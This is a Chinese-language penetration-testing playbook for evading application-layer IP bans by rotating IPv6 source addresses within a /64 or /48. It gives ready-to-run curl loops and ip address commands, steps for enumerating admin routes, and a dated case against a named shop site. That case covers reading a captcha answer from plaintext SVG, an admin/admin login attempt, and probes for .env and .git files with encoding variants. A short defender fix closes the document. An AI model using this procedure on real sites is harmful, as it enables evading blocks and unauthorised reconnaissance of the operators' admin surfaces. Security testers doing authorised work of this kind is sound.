# IPv6 源地址轮换绕过应用层 IP 封禁（封禁按 /128 记账）

## 适用面
自研/轻量后端（Node/Express、Go、PHP）在应用层自建 IP 黑名单（中间件把客户端地址字符串直接当键，配 `public_block_minutes` 之类的封禁时长），前置 Cloudflare 或宝塔 WAF。
IPv4 出口被 403 `ip_blocked` 拦住时，只要验证端持有一段可自由配址的 IPv6 前缀（云主机常见 /64，个别 /48），换一个源地址即可立即恢复真实业务面。

**判据一句话：同一 /48 内不同源地址、同一时刻、同一路径，一部分稳定 403 `ip_blocked`、一部分稳定 200，且 CF 边缘 IP 与结果无相关性 → 封禁粒度是单个 /128，可无限轮换。**

## 前置条件
1. 目标支持 IPv6（`dig AAAA <host>` 有记录；Cloudflare 代理域名默认双栈）。
2. 验证端有 IPv6 全局地址，且能绑定多个源地址：
   ```bash
   ip -6 addr show scope global
   # 持 /64 时可任意加地址（不影响路由，本机自用）
   ip addr add 2a01:xxxx:yy::1234/64 dev eth0
   ```
3. **所有请求必须 `--noproxy '*'` 直连**。平台/本机 mitm 代理会改写出口地址族，是本类目标第一号假阴性来源（典型表现：全 403，或 TLS EOF / 000）。
4. 建议加 `--http1.1`，避免部分边缘的 HTTP/2 连接复用干扰对照。

## 步骤 1：基线——确认 IPv4 出口被应用层封禁
```bash
curl -sk --noproxy '*' --http1.1 -o /dev/null \
  -w 'v4 %{http_code} %{size_download}\n' https://<host>/<api-path>
```
期望：`403` + `{"ok":false,"code":"ip_blocked","msg":"..."}`。
若返回 CF 520/522，说明该出口同时撞上回源失败，不能作为封禁基线，换一个 IPv4 或直接进步骤 2。

## 步骤 2：只换 IPv6 源地址重放同一请求
```bash
for ip in 2a01:xxxx:yy::101 2a01:xxxx:yy::203 2a01:xxxx:yy::301 2a01:xxxx:yy::701; do
  printf '%s ' "$ip"
  curl -6 -sk --noproxy '*' --http1.1 --interface "$ip" -o /dev/null \
    -w '%{http_code} %{size_download} %{remote_ip}\n' https://<host>/<api-path>
  sleep 0.6
done
```
判定：
- 部分地址 200 且返回**真实业务 JSON**（不是拦截页）→ 绕过成立；
- 同一 /48 内同时出现稳定 403 与稳定 200 → 封禁按单个 /128 记账，不是段封禁；
- 所有地址都 403 → 段级封禁或 CF 层封禁，本打法不适用（转查 CF 侧）；
- 所有地址都 520/000 → 先排除代理与回源故障，不要当成"被封"。

## 步骤 3：多轮对照，排除抖动
每个地址至少 3 轮、同刻交错，记录 `%{http_code} %{size_download} %{remote_ip}`。若 CF 边缘 IP 在 200/403 两组间漂移而结果稳定，即可确认判定维度是源地址。

## 步骤 4：在绕过通道下清点真实可达面
```bash
curl -6 -sk --noproxy '*' --http1.1 --interface <未封地址> -o /dev/null \
  -w '%{http_code} %{size_download}\n' https://<host>/<admin-prefix>/<probe>
```
- `/admin/login-config`、`/admin/captcha`、`/panel` 这类非鉴权路由常为 200，能直接暴露后台配置、验证码实现与前端路由表；
- 业务路由仍 401 属正常：**IP 层绕过 ≠ 鉴权绕过**，两条结论必须分开写。

## 步骤 5：界定影响边界（必做，避免夸大）
匿名批量抽查 `/admin/*` / `/api/*` 业务路由，统计 401/403/200 分布。只有 200 且 body 为真实数据才算拿到东西；401 只能证明"网络可达"。同时记录第二、第三道闸（服务端强制 Turnstile、宝塔弱口令拦截、WAF 规则名拦截等）——它们决定这条路能走多远。

## 失败/假阴性排查清单
| 现象 | 原因 |
|---|---|
| 全部 403 `ip_blocked` | 走了 mitm 代理（去掉 `--noproxy '*'` 就复现）；或目标确为段封禁/CF 层封禁 |
| 全部 000 / TLS EOF | 代理改写、SNI 不对、或该地址族不通；先 `curl -6 -sv` 看握手 |
| 部分 520 | 该出口撞回源失败，不能算"被封"也不能算"未封" |
| 伪造 `X-Forwarded-For` 无效 | CF/反代会覆盖，实测无收益（403/17B 一类），不要浪费时间 |
| 200 但不是业务数据 | 可能是 WAF 拦截页/挑战页，比对 body 关键字与 Content-Type |

## 已复现实例（2026-11-11，task#198 / finding#1853）
- 目标：`https://shop.proplus.cv`（ProPlus 兑换/直充站，Node + pm2 进程 `proplus-bff`，Cloudflare 前置，二级宝塔 WAF）。
- 基线：IPv4 出口 → `GET /api/products` = **403 / 107B** / `{"ok":false,"code":"ip_blocked","msg":"你的网络暂时被限制访问，请稍后再试或联系客服"}`。
- 绕过：同一 /48 内 `::203 / ::301 / ::701` 各 3 轮 = **200 / 4349B**，返回 26 个商品（含 `price_cents` 与 SKU）；同 /48 的 `::101` 恒 **403 / 107B** 作反向对照。
- 通道下可见：`/admin/login-config` 200/87B（`turnstile=true, captcha_mode=off`）、`/admin/captcha` 200/1192B 明文 SVG（`<text>` 节点直接给出字符，无需 OCR）、`/panel` 200/670907B 后台单文件 SSR、`/api/pay/notify` 200/9B `fail-sign`。
- 边界：21 条 `/admin/*` 业务路由（dashboard、me、settings、security/ip、orders、cards、export/*、audit、products、users/1、admins、apikeys、coupons、search、dispatch/state 等）**全部 401 / 34B** `{"ok":false,"code":"unauthorized"}`；`POST /admin/login` 空体 401 `captcha_required`、伪造 token 401 `captcha_failed`（Turnstile 服务端强制且在口令校验之前）；`admin/admin` 被宝塔弱口令规则 403 拦截。
- 静态文件面：`/server/.env`、`/.env`、`/.git/config` 及其 `//`、`/./`、`%2e`、`%65`、大小写等 10 余种编码变体均被宝塔 WAF 403 拦截；`/server/.env.example`、`package.json`、`index.js`、`data.db` 等 404 → 静态根为 `server/` 但未取到凭据。
- 结论：只拆了 IP 层这一道，后台鉴权与 Turnstile 仍在；历史上"该站 /api/* 被封不可达"的判定均为 IPv4 出口被拉黑造成的假阴性。

## 防守方修复建议
按 IPv6 /64（至少 /64，理想 /48）聚合记账；入键前先做地址规范化（`::` 压缩形态一致），否则同一地址的不同写法还能再绕一层；并把 CF 的 `CF-Connecting-IP` 与实际 TCP 源地址做一致性校验。